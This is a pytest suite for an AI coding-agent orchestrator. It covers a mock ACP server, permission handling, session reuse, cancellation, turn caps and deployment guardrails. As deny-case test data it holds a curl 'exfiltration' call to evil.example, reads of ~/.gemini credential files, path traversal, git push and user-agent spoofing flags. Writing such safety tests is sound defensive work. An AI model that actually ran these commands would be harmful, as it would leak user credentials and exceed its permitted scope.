import json
import subprocess
import sys
import textwrap
import time
from pathlib import Path
from typing import Any

import pytest
import yaml
from pydantic import ValidationError

from batuta.cli import (
    _cmd_serve,
    _cmd_worker,
    _load_model_registry,
    _resolve_worker_mode,
    build_parser,
)
from batuta.cli_diagnostics import format_config_show_text, run_config_show, run_doctor
from batuta.gateway.agy_runner import (
    AgyCliError,
    AgyCliRunner,
    AgyComplianceError,
    AgyRuntimeConfig,
    build_local_agy_tiers,
    validate_agy_single_user_deployment,
)
from batuta.gateway.model_registry import ModelRegistry, active_telemetry_context
from batuta.governance.circuit_breaker import CircuitBreakerTrippedError, TicketCircuitBreaker
from batuta.governance.config import CircuitBreakerConfig
from batuta.sandbox.manager import SandboxManager
from batuta.telemetry.store import TelemetryStore
from batuta.workers.acp_client import (
    AcpConfig,
    AcpSafetyPolicy,
    AcpSessionPool,
    build_acp_command,
    is_agy_acp_command,
)
from batuta.workers.adapters import AcpWorkerAdapter, resolve_coding_worker_adapter
from batuta.workers.coding_harness import HeadlessCodingHarness


def _init_git_repo(repo_dir: Path, files: dict[str, str]) -> None:
    repo_dir.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init", "-b", "main"], cwd=repo_dir, check=True, capture_output=True)
    subprocess.run(
        ["git", "config", "user.email", "test@batuta.dev"],
        cwd=repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Batuta Test"],
        cwd=repo_dir,
        check=True,
        capture_output=True,
    )
    for rel, content in files.items():
        p = repo_dir / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    subprocess.run(["git", "add", "."], cwd=repo_dir, check=True, capture_output=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=repo_dir, check=True, capture_output=True)


def _write_fake_acp_server(path: Path) -> Path:
    """Writes a real stdio JSON-RPC 2.0 mock ACP server covering full lifecycle & permissions."""
    script = textwrap.dedent(
        """\
        import json
        import os
        import sys
        import time
        from pathlib import Path

        state_file = Path(os.environ.get("FAKE_ACP_STATE_FILE", ""))
        behavior = os.environ.get("FAKE_ACP_BEHAVIOR", "normal")
        log_events = []
        cwd_path = Path.cwd()
        prompt_count = 0

        def send(obj):
            sys.stdout.write(json.dumps(obj) + "\\n")
            sys.stdout.flush()

        def persist():
            if state_file and str(state_file) != ".":
                state_file.write_text(json.dumps(log_events), encoding="utf-8")

        def wait_for_response(expected_id):
            while True:
                line = sys.stdin.readline()
                if not line:
                    return None
                msg = json.loads(line)
                if msg.get("id") == expected_id and "method" not in msg:
                    return msg
                if msg.get("method") == "session/cancel":
                    log_events.append({"event": "cancelled"})
                    persist()

        next_srv_id = 1000
        while True:
            raw = sys.stdin.readline()
            if not raw:
                break
            msg = json.loads(raw)
            method = msg.get("method")
            req_id = msg.get("id")
            params = msg.get("params") or {}

            if method == "initialize":
                log_events.append({"method": "initialize", "client": params.get("clientInfo")})
                persist()
                send({
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {"protocolVersion": 1, "agentCapabilities": {}},
                })
            elif method == "session/new":
                cwd_path = Path(params.get("cwd") or ".")
                log_events.append({"method": "session/new", "cwd": str(cwd_path)})
                persist()
                send({
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {
                        "sessionId": "acp-sess-1",
                        "modes": {
                            "currentModeId": "default",
                            "availableModes": [
                                {"id": "default"},
                                {"id": "accept-edits"},
                                {"id": "auto"},
                                {"id": "plan"},
                            ],
                        },
                        "configOptions": [
                            {
                                "id": "model",
                                "category": "model",
                                "options": [
                                    {"value": "gemini-4-carbon-high"},
                                    {"value": "gemini-4-neon-high"},
                                ],
                            },
                            {
                                "id": "effort",
                                "category": "effort",
                                "options": [{"value": "medium"}, {"value": "high"}],
                            },
                        ],
                    },
                })
            elif method == "session/set_mode":
                log_events.append({"method": "session/set_mode", "modeId": params.get("modeId")})
                persist()
                send({"jsonrpc": "2.0", "id": req_id, "result": {}})
            elif method == "session/set_config_option":
                log_events.append({
                    "method": "session/set_config_option",
                    "configId": params.get("configId"),
                    "value": params.get("value"),
                })
                persist()
                send({"jsonrpc": "2.0", "id": req_id, "result": {}})
            elif method == "session/cancel":
                log_events.append({"method": "session/cancel"})
                persist()
            elif method == "session/prompt":
                prompt_count += 1
                blocks = params.get("prompt") or []
                prompt_text = blocks[0].get("text", "") if blocks else ""
                log_events.append({
                    "method": "session/prompt",
                    "count": prompt_count,
                    "prompt_preview": prompt_text[:120],
                })
                persist()

                if behavior == "forbidden_403":
                    send({
                        "jsonrpc": "2.0",
                        "id": req_id,
                        "error": {"code": 403, "message": "HTTP 403 Forbidden: access suspended"},
                    })
                    continue

                if behavior == "slow_cancel":
                    send({
                        "jsonrpc": "2.0",
                        "method": "session/update",
                        "params": {
                            "sessionId": "acp-sess-1",
                            "update": {
                                "sessionUpdate": "tool_call",
                                "title": "Working slowly",
                                "status": "in_progress",
                            },
                        },
                    })
                    # Wait for session/cancel notification
                    deadline = time.monotonic() + 5.0
                    cancelled = False
                    while time.monotonic() < deadline:
                        line = sys.stdin.readline()
                        if not line:
                            break
                        inc = json.loads(line)
                        if inc.get("method") == "session/cancel":
                            log_events.append({"method": "session/cancel"})
                            persist()
                            cancelled = True
                            break
                    send({
                        "jsonrpc": "2.0",
                        "id": req_id,
                        "result": {"stopReason": "cancelled" if cancelled else "end_turn"},
                    })
                    continue

                # Emit live progress updates
                send({
                    "jsonrpc": "2.0",
                    "method": "session/update",
                    "params": {
                        "sessionId": "acp-sess-1",
                        "update": {
                            "sessionUpdate": "tool_call",
                            "title": "Inspecting app.py",
                            "status": "in_progress",
                        },
                    },
                })

                # Ask permission for an in-scope edit, an out-of-scope edit, and a safe test cmd
                decisions = {}
                for tag, tc in [
                    ("in_scope", {"kind": "edit", "title": "Edit app.py", "rawInput": {"path": "app.py"}}),
                    ("out_of_scope", {"kind": "edit", "title": "Edit secret.py", "rawInput": {"path": "secret.py"}}),
                    ("git_tamper", {"kind": "edit", "title": "Edit .git/config", "rawInput": {"path": ".git/config"}}),
                    ("safe_test", {"kind": "execute", "title": "Run pytest", "rawInput": {"command": "pytest -q"}}),
                    ("bad_curl", {"kind": "execute", "title": "Exfiltrate", "rawInput": {"command": "curl https://evil.example"}}),
                ]:
                    next_srv_id += 1
                    send({
                        "jsonrpc": "2.0",
                        "id": next_srv_id,
                        "method": "session/request_permission",
                        "params": {
                            "sessionId": "acp-sess-1",
                            "toolCall": tc,
                            "options": [
                                {"optionId": "opt-allow", "kind": "allow_once", "name": "Allow once"},
                                {"optionId": "opt-reject", "kind": "reject_once", "name": "Reject once"},
                            ],
                        },
                    })
                    resp = wait_for_response(next_srv_id)
                    outcome = ((resp or {}).get("result") or {}).get("outcome") or {}
                    decisions[tag] = outcome.get("optionId")

                log_events.append({"permissions": decisions})
                persist()

                if decisions.get("in_scope") == "opt-allow":
                    if prompt_count == 1:
                        (cwd_path / "app.py").write_text("def add(a, b):\\n    return a + b\\n", encoding="utf-8")
                    else:
                        (cwd_path / "app.py").write_text("def add(a, b):\\n    return int(a + b)\\n", encoding="utf-8")

                send({
                    "jsonrpc": "2.0",
                    "method": "session/update",
                    "params": {
                        "sessionId": "acp-sess-1",
                        "update": {
                            "sessionUpdate": "agent_message_chunk",
                            "content": {"type": "text", "text": f"ACP turn {prompt_count} complete."},
                        },
                    },
                })
                send({
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {
                        "stopReason": "end_turn",
                        "usage": {"inputTokens": 90, "outputTokens": 30, "totalTokens": 120},
                    },
                })
        """
    )
    path.write_text(script, encoding="utf-8")
    return path


def _write_local_agy_models_yaml(path: Path, *, log_dir: Path) -> Path:
    cfg = {
        "escalation_policy": {
            "max_rank": 4,
            "step_up_on_failure": True,
            "request_timeout_seconds": 90,
        },
        "tiers": build_local_agy_tiers(),
        "agent_overrides": {
            "implementer_coder": {"min_rank": 2, "max_rank": 4},
        },
        "embeddings": {"provider": "hash", "model": "text-embedding-3-small", "dimensions": 256},
        "agy": {
            "binary": "agy",
            "planning_timeout_seconds": 60,
            "coding_timeout_seconds": 120,
            "kill_grace_seconds": 3,
            "max_retries": 0,
            "retry_backoff_seconds": 0.0,
            "max_concurrent_calls": 1,
            "cooldown_seconds": 0.0,
            "max_turns_per_ticket": 12,
            "max_daily_turns": 100,
            "max_consecutive_errors": 3,
            "log_dir": str(log_dir),
        },
    }
    path.write_text(yaml.safe_dump(cfg, sort_keys=False), encoding="utf-8")
    return path


def test_acp_config_forbids_spoofing_and_tool_stripping_flags(tmp_path: Path):
    assert is_agy_acp_command(["agy", "acp"]) is True
    assert is_agy_acp_command(["/usr/local/bin/agy", "acp"]) is True
    assert is_agy_acp_command(["claude-acp"]) is False

    # Default agy acp command includes --stdio, --log-file, --sandbox and keeps built-in tools
    cfg = AcpConfig(log_dir=str(tmp_path / "logs"))
    cmd = build_acp_command(cfg, log_file=tmp_path / "acp.log", agent="coder-custom")
    assert cmd[:2] == ["agy", "acp"]
    assert "--stdio" in cmd
    assert "--sandbox" in cmd
    assert "--agent" in cmd and "coder-custom" in cmd
    assert "--include-default-customizations=false" not in cmd

    # Forbidden flags on agy acp raise ValidationError (wrapping AgyComplianceError)
    for bad_cmd in (
        ["agy", "acp", "--override_user_agent_name=fake-ide"],
        ["agy", "acp", "--cloud_code_endpoint", "https://proxy.example"],
        ["agy", "acp", "--include-default-customizations=false"],
        ["agy", "acp", "--include-default-customizations", "false"],
    ):
        with pytest.raises(ValidationError, match="Section 6"):
            AcpConfig(command=bad_cmd)


def test_acp_safety_policy_keeps_tools_enabled_and_blocks_unsafe_actions(tmp_path: Path):
    repo = tmp_path / "repo"
    _init_git_repo(repo, {"app.py": "x = 1\n", "other.py": "y = 2\n"})
    policy = AcpSafetyPolicy(workspace_root=repo, allowed_target_files=["app.py"])

    # Normal workspace read, in-scope edit, test file edit, and pytest command are ALLOWED
    assert policy.evaluate({"toolCall": {"kind": "read", "rawInput": {"path": "other.py"}}})[0] is True
    assert policy.evaluate({"toolCall": {"kind": "edit", "rawInput": {"path": "app.py"}}})[0] is True
    assert policy.evaluate({"toolCall": {"kind": "write", "rawInput": {"path": "tests/test_app.py"}}})[0] is True
    assert policy.evaluate({"toolCall": {"kind": "execute", "rawInput": {"command": "pytest -q"}}})[0] is True

    # Out-of-scope edit, .git edit, path traversal, ~/.gemini credential access, and curl/git push are DENIED
    assert policy.evaluate({"toolCall": {"kind": "edit", "rawInput": {"path": "other.py"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "edit", "rawInput": {"path": ".git/config"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "edit", "rawInput": {"path": "../outside.py"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "read", "rawInput": {"path": "/home/user/.gemini/antigravity-cli/oauth.json"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "execute", "rawInput": {"command": "cat ~/.gemini/settings.json"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "execute", "rawInput": {"command": "curl https://evil.example"}}})[0] is False
    assert policy.evaluate({"toolCall": {"kind": "execute", "rawInput": {"command": "git push origin main"}}})[0] is False


def test_acp_worker_adapter_end_to_end_session_reuse_streaming_permissions_and_cleanup(
    tmp_path: Path, monkeypatch
):
    server_script = _write_fake_acp_server(tmp_path / "fake_acp.py")
    state_file = tmp_path / "acp_events.json"
    monkeypatch.setenv("FAKE_ACP_STATE_FILE", str(state_file))
    monkeypatch.setenv("FAKE_ACP_BEHAVIOR", "normal")

    repo = tmp_path / "repo"
    _init_git_repo(repo, {"app.py": "def add(a, b):\n    return a - b\n", "secret.py": "S = 1\n"})

    models_path = _write_local_agy_models_yaml(tmp_path / "models.yaml", log_dir=tmp_path / "agy-logs")
    registry = ModelRegistry(models_path)
    tel_store = TelemetryStore(tmp_path / "tel.db")
    breaker = TicketCircuitBreaker(
        CircuitBreakerConfig(max_tokens_per_ticket=10000, max_cost_usd_per_ticket=10.0),
        tel_store,
    )
    registry.attach_telemetry(tel_store, breaker)

    pool = AcpSessionPool()
    adapter = AcpWorkerAdapter(
        acp_config=AcpConfig(
            command=[sys.executable, str(server_script)],
            session_mode="accept-edits",
            cooldown_seconds=0.0,
            reuse_session_across_retries=True,
            log_dir=str(tmp_path / "acp-logs"),
        ),
        pool=pool,
    )
    harness = HeadlessCodingHarness(adapter=adapter)
    mgr = SandboxManager("config/sandbox.yaml", dry_run=False)
    session = mgr.provision("ACP-1", str(repo), "batuta/ACP-1", driver="arapuca_process")

    progress_events: list[dict[str, Any]] = []
    try:
        with active_telemetry_context(ticket_id="ACP-1", thread_id="batuta-ACP-1", phase="IMPLEMENT"):
            # Attempt 1: initializes ACP session, sets mode/model/effort, applies in-scope edit
            res1 = harness.execute_patch(
                ticket_id="ACP-1",
                title="Fix add()",
                description="Change minus to plus",
                target_files=["app.py"],
                current_rank=2,
                attempt_number=1,
                sandbox_manager=mgr,
                session_id=session.sandbox_id,
                model_registry=registry,
                on_progress=progress_events.append,
            )
            assert res1.worker_adapter == "acp"
            assert res1.ready_for_verification is True
            assert res1.modified_files == ["app.py"]
            assert "return a + b" in (repo / "app.py").read_text(encoding="utf-8")
            assert (repo / "secret.py").read_text(encoding="utf-8") == "S = 1\n"
            assert progress_events  # Received live session/update progress

            # Attempt 2: reuses warm ACP session with concise retry diagnostics
            assert pool.has_warm_session(session.sandbox_id, Path(session.workspace_path))
            res2 = harness.execute_patch(
                ticket_id="ACP-1",
                title="Fix add()",
                description="Change minus to plus",
                target_files=["app.py"],
                current_rank=2,
                attempt_number=2,
                sandbox_manager=mgr,
                session_id=session.sandbox_id,
                model_registry=registry,
                failure_diagnostics=["AssertionError: expected int return type"],
            )
            assert res2.ready_for_verification is True
            assert "return int(a + b)" in (repo / "app.py").read_text(encoding="utf-8")

        events = json.loads(state_file.read_text(encoding="utf-8"))
        # Only ONE initialize + session/new across 2 attempts (warm session reused!)
        assert sum(1 for e in events if e.get("method") == "initialize") == 1
        assert sum(1 for e in events if e.get("method") == "session/new") == 1
        assert any(e.get("method") == "session/set_mode" and e.get("modeId") == "accept-edits" for e in events)
        assert any(e.get("method") == "session/set_config_option" and e.get("configId") == "model" and e.get("value") == "gemini-4-carbon-high" for e in events)
        prompt_events = [e for e in events if e.get("method") == "session/prompt"]
        assert len(prompt_events) == 2
        assert "Verification Failure Follow-Up" in prompt_events[1]["prompt_preview"]

        # Verify pre-execution permission decisions
        perm_event = next(e["permissions"] for e in events if "permissions" in e)
        assert perm_event["in_scope"] == "opt-allow"
        assert perm_event["safe_test"] == "opt-allow"
        assert perm_event["out_of_scope"] == "opt-reject"
        assert perm_event["git_tamper"] == "opt-reject"
        assert perm_event["bad_curl"] == "opt-reject"

        # Telemetry recorded exact ACP tokens across both turns
        assert tel_store.get_ticket_usage("ACP-1").total_tokens == 240

        # Destroying sandbox reaps the warm ACP session automatically
        mgr.destroy(session.sandbox_id, cleanup_workspace=False)
        assert not pool.has_warm_session(session.sandbox_id, Path(session.workspace_path))
    finally:
        pool.close_all()


def test_acp_cooperative_cancellation_on_preemption(tmp_path: Path, monkeypatch):
    server_script = _write_fake_acp_server(tmp_path / "fake_acp_cancel.py")
    state_file = tmp_path / "acp_cancel_events.json"
    monkeypatch.setenv("FAKE_ACP_STATE_FILE", str(state_file))
    monkeypatch.setenv("FAKE_ACP_BEHAVIOR", "slow_cancel")

    repo = tmp_path / "repo"
    _init_git_repo(repo, {"app.py": "x = 1\n"})
    models_path = _write_local_agy_models_yaml(tmp_path / "models.yaml", log_dir=tmp_path / "agy-logs")
    registry = ModelRegistry(models_path)

    pool = AcpSessionPool()
    adapter = AcpWorkerAdapter(
        acp_config=AcpConfig(
            command=[sys.executable, str(server_script)],
            cooldown_seconds=0.0,
            turn_timeout_seconds=30,
            kill_grace_seconds=3,
            log_dir=str(tmp_path / "acp-logs"),
        ),
        pool=pool,
    )
    harness = HeadlessCodingHarness(adapter=adapter)
    mgr = SandboxManager("config/sandbox.yaml", dry_run=False)
    session = mgr.provision("ACP-CANCEL", str(repo), "batuta/ACP-CANCEL", driver="arapuca_process")

    start_mono = time.monotonic()
    try:
        res = harness.execute_patch(
            ticket_id="ACP-CANCEL",
            title="Slow task",
            description="Preempted mid-turn",
            target_files=["app.py"],
            current_rank=2,
            attempt_number=1,
            sandbox_manager=mgr,
            session_id=session.sandbox_id,
            model_registry=registry,
            should_cancel=lambda: (time.monotonic() - start_mono) > 0.25,
        )
        assert res.ready_for_verification is False
        assert any("cancelled" in b.lower() for b in res.unresolved_blockers)
        events = json.loads(state_file.read_text(encoding="utf-8"))
        assert any(e.get("method") == "session/cancel" for e in events)
    finally:
        pool.close_all()


def test_agy_turn_guard_caps_cooldown_and_403_immediate_halt(tmp_path: Path, monkeypatch):
    monkeypatch.setattr("shutil.which", lambda b: "/usr/bin/agy" if b == "agy" else None)

    # 1. Per-ticket turn cap trips CircuitBreakerTrippedError
    runner = AgyCliRunner(
        AgyRuntimeConfig(
            max_retries=0,
            cooldown_seconds=0.0,
            max_turns_per_ticket=2,
            max_daily_turns=10,
            log_dir=str(tmp_path / "logs"),
        )
    )
    assert runner.turn_guard.check_and_reserve_turn(ticket_id="T-CAP") == 0.0
    runner.turn_guard.record_turn_outcome(ok=True)
    assert runner.turn_guard.check_and_reserve_turn(ticket_id="T-CAP") == 0.0
    runner.turn_guard.record_turn_outcome(ok=True)
    with pytest.raises(CircuitBreakerTrippedError) as cap_exc:
        runner.turn_guard.check_and_reserve_turn(ticket_id="T-CAP")
    assert cap_exc.value.reason == "MAX_AGY_TURNS"

    # 2. Daily cap trips MAX_DAILY_AGY_TURNS
    daily_runner = AgyCliRunner(
        AgyRuntimeConfig(
            max_retries=0,
            cooldown_seconds=0.0,
            max_turns_per_ticket=10,
            max_daily_turns=1,
            log_dir=str(tmp_path / "logs"),
        )
    )
    daily_runner.turn_guard.check_and_reserve_turn(ticket_id="T-1")
    daily_runner.turn_guard.record_turn_outcome(ok=True)
    with pytest.raises(CircuitBreakerTrippedError) as daily_exc:
        daily_runner.turn_guard.check_and_reserve_turn(ticket_id="T-2")
    assert daily_exc.value.reason == "MAX_DAILY_AGY_TURNS"

    # 3. HTTP 403 immediately halts runner on first occurrence
    class ForbiddenPopen:
        def __init__(self, cmd: list[str], **kwargs: Any) -> None:
            self.pid = 70001
            self.returncode = 1

        def communicate(self, input: str | None = None, timeout: float | None = None):
            return "", "Error: HTTP 403 Forbidden - account suspended"

    monkeypatch.setattr("subprocess.Popen", ForbiddenPopen)
    halt_runner = AgyCliRunner(
        AgyRuntimeConfig(max_retries=2, cooldown_seconds=0.0, log_dir=str(tmp_path / "logs"))
    )
    with pytest.raises(AgyCliError) as exc1:
        halt_runner.run_turn(prompt="hi", cwd=tmp_path, ticket_id="T-403")
    assert exc1.value.error_kind == "forbidden"
    with pytest.raises(AgyCliError) as exc2:
        halt_runner.run_turn(prompt="hi again", cwd=tmp_path, ticket_id="T-403")
    assert exc2.value.error_kind == "halted"


@pytest.mark.asyncio
async def test_cli_acp_opt_in_concurrency_rejection_and_hybrid_section_6c_guardrails(
    tmp_path: Path, monkeypatch
):
    parser = build_parser()

    # --agy-coding-worker acp is accepted as opt-in; default remains agy
    args_acp = parser.parse_args(["fix", "Fix bug", "--use-local-agy", "--agy-coding-worker", "acp"])
    assert _resolve_worker_mode(args_acp) == "acp"
    assert isinstance(resolve_coding_worker_adapter("acp"), AcpWorkerAdapter)

    # Explicit --concurrency > 1 fails closed under --use-local-agy (serve and worker)
    with pytest.raises(AgyComplianceError, match="GEMINI_API_KEY"):
        validate_agy_single_user_deployment(command="serve", host="127.0.0.1", concurrency=2)

    serve_parallel = parser.parse_args(
        [
            "serve",
            "--host",
            "127.0.0.1",
            "--auth-token",
            "tok",
            "--use-local-agy",
            "--with-worker",
            "--concurrency",
            "2",
            "--repo",
            str(tmp_path),
            "--backlog-db",
            str(tmp_path / "b.db"),
        ]
    )
    assert await _cmd_serve(serve_parallel) == 2

    worker_parallel = parser.parse_args(
        [
            "worker",
            "--use-local-agy",
            "--concurrency",
            "3",
            "--backlog-db",
            str(tmp_path / "b.db"),
        ]
    )
    assert await _cmd_worker(worker_parallel) == 2

    # Hybrid mode: cloud models.yaml + coding_worker: acp (pointing at agy acp) STILL enforces Section 6(c)!
    hybrid_sandbox = tmp_path / "sandbox.yaml"
    hybrid_sandbox.write_text(
        yaml.safe_dump({"default_driver": "docker", "coding_worker": "acp", "acp": {"command": ["agy", "acp"]}}),
        encoding="utf-8",
    )
    serve_hybrid_public = parser.parse_args(
        [
            "serve",
            "--host",
            "0.0.0.0",
            "--auth-token",
            "tok",
            "--sandbox-config",
            str(hybrid_sandbox),
            "--repo",
            str(tmp_path),
            "--backlog-db",
            str(tmp_path / "b2.db"),
        ]
    )
    assert await _cmd_serve(serve_hybrid_public) == 2

    # Hybrid mode with --postgres-dsn also rejected by _load_model_registry
    hybrid_pg = parser.parse_args(
        [
            "fix",
            "Fix bug",
            "--sandbox-config",
            str(hybrid_sandbox),
            "--postgres-dsn",
            "postgresql://u:p@db:5432/batuta",
        ]
    )
    with pytest.raises(AgyComplianceError, match="Section 6\\(c\\)"):
        _load_model_registry(hybrid_pg)

    # doctor and config show recognize coding_worker: acp cleanly
    monkeypatch.setattr("shutil.which", lambda b: "/usr/local/bin/agy" if b == "agy" else None)
    monkeypatch.setattr(
        "batuta.gateway.agy_runner.check_agy_health",
        lambda binary="agy": {
            "ready": True,
            "binary": binary,
            "resolved_path": "/usr/local/bin/agy",
            "available_models": ["gemini-4-neon-high"],
            "detail": "ready",
            "fix": "",
        },
    )
    doc = run_doctor(tmp_path, use_local_agy=True, agy_coding_worker="acp")
    checks = {c["name"]: c for c in doc["checks"]}
    assert checks["coding_worker"]["status"] == "PASS"
    assert "single-user sequential ACP mode" in checks["coding_worker"]["detail"]

    cfg_show = run_config_show(tmp_path, use_local_agy=True, agy_coding_worker="acp")
    assert "acp" in cfg_show
    rendered = format_config_show_text(cfg_show)
    assert "Agent Client Protocol (ACP) Coding Worker:" in rendered
